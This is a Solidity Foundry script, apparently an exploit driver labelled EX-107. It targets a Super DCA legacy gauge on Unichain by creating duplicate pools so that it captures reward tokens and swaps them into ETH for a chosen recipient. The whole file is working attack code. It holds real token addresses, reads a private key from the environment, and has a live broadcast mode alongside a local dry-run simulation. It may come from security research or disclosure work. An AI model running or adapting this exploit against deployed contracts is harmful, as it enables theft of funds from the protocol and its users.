// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {Script, console2} from "forge-std/Script.sol";
import {StdCheats} from "forge-std/StdCheats.sol";
import {ExploitHelper, IERC20} from "../src/ExploitHelper.sol";

/// EX-107 Super DCA legacy gauge duplicate-pool capture (Unichain chain id 130).
/// ACTION=setup   : deploys helper, initializes both duplicate pools (USDC/DCA + ETH/DCA, spacing 60),
///                  adds L=1 full-range dust position to each. Pending reward at first add is consumed to dev.
/// ACTION=trigger : triggers both duplicate pools and swaps captured DCA -> native ETH via the legacy ETH/DCA pool.
/// Reads PRIVATE_KEY / HELPER_ADDRESS / RECIPIENT / ACTION from env only.
contract Execute is Script, StdCheats {
    address constant DCA  = 0xb1599CDE32181f48f89683d3C5Db5C5D2C7C93cc;
    address constant USDC = 0x078D782b760474a361dDA0AF3839290b0EF57AD6;

    function run() external {
        bool confirmed = keccak256(bytes(vm.envOr("CONFIRM_BROADCAST", string("")))) == keccak256("YES");
        bool dry = keccak256(bytes(vm.envOr("DRY_RUN", string("")))) == keccak256("1");
        require(confirmed || dry, "ABORT: set DRY_RUN=1 or CONFIRM_BROADCAST=YES");

        uint256 pk = vm.envUint("PRIVATE_KEY");
        address actor = vm.addr(pk);
        string memory action = vm.envOr("ACTION", string("setup"));
        address recipient = vm.envOr("RECIPIENT", actor);
        bytes32 actionHash = keccak256(bytes(action));
        bytes32 setupHash = keccak256(bytes("setup"));
        bytes32 triggerHash = keccak256(bytes("trigger"));

        if (dry) {
            vm.startPrank(actor, actor);
            vm.deal(actor, 1 ether);
            // local simulation cheat funding only (never used in broadcast mode):
            deal(DCA, actor, 1e18);
            deal(USDC, actor, 1e6);
        } else {
            vm.startBroadcast(pk);
        }

        if (actionHash == setupHash) {
            ExploitHelper h = new ExploitHelper();
            IERC20(DCA).approve(address(h), type(uint256).max);
            IERC20(USDC).approve(address(h), type(uint256).max);
            h.initializeUsdc();
            h.initializeEth();
            h.addUsdc(actor);
            h.addEth{value: 1 wei}(payable(actor));
            console2.log("helper", address(h));
            console2.log("action", "setup");
        } else if (actionHash == triggerHash) {
            address helperAddr = vm.envAddress("HELPER_ADDRESS");
            ExploitHelper(payable(helperAddr)).triggerAndSell(payable(recipient));
            console2.log("helper", helperAddr);
            console2.log("action", "trigger");
            console2.log("recipient", recipient);
        } else {
            revert("ABORT: ACTION must be setup or trigger");
        }

        if (dry) vm.stopPrank(); else vm.stopBroadcast();
        console2.log("mode", dry ? "DRY_RUN_LOCAL_SIMULATION" : "BROADCAST");
    }
}
